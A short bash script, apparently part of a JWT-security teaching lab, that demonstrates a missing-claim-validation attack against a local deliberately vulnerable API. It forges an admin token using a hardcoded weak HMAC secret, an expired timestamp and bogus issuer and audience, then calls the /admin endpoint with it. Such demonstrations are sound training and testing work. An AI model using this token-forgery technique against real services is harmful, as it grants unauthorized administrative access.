#!/usr/bin/env bash
# Attack #5 — missing claim validation (expired / wrong-audience / wrong-issuer)
#
# The vulnerable verifier validates the signature but not `exp`, `iss`, or
# `aud`. A token issued years ago, or one minted by a completely different
# service, is still accepted.
#
# Target: vulnerable-api (default :4000).
set -euo pipefail
BASE="${BASE:-http://localhost:4000}"

b64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }

SECRET="secret123"
HEADER=$(printf '{"alg":"HS256","typ":"JWT"}' | b64url)
# exp in the past, wrong iss and aud.
PAYLOAD=$(printf '{"sub":"admin","role":"admin","iat":1000000000,"exp":1000000001,"iss":"some-other-service","aud":"not-this-api"}' | b64url)
SIG=$(printf '%s' "${HEADER}.${PAYLOAD}" | openssl dgst -sha256 -mac HMAC -macopt "key:${SECRET}" -binary | b64url)
TOKEN="${HEADER}.${PAYLOAD}.${SIG}"

echo "[+] Token with expired exp + bogus iss/aud:"
echo "$TOKEN"
echo
echo "[+] Calling /admin — vulnerable server accepts it:"
curl -sS -H "Authorization: Bearer ${TOKEN}" "${BASE}/admin"
echo
